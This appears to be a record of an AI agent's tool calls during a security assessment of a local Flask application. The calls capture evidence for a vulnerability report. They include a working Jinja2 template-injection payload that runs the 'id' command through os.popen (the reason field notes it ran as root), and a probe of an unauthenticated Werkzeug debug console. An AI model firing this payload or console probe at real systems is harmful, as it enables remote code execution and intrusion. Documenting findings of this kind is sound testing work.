# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssti_rce_packet","params":{"headers":{"Cookie":"session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUcCg.H_ieCVLjJXXf0JvhpORpNmZPDpw"},"method":"GET","query":{"date":"{{7*7}}|{{cycler.__init__.__globals__.os.popen('id').read()}}"},"timeout":15,"url":"http://127.0.0.1:5003/remind"},"reason":"取得 SSTI {{7*7}}=49 与 os.popen('id')=uid=0(root) 的完整一手请求响应报文，用于 RCE 风险上报","tool_name":"do_http_request"},{"identifier":"console_page_packet","params":{"method":"GET","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:5003/console"},"reason":"取得未认证 /console Werkzeug 调试控制台页面与 SECRET/EVALEX 字段的完整一手报文，用于风险上报","tool_name":"do_http_request"}],"identifier":"collect_risk_packets"}
```

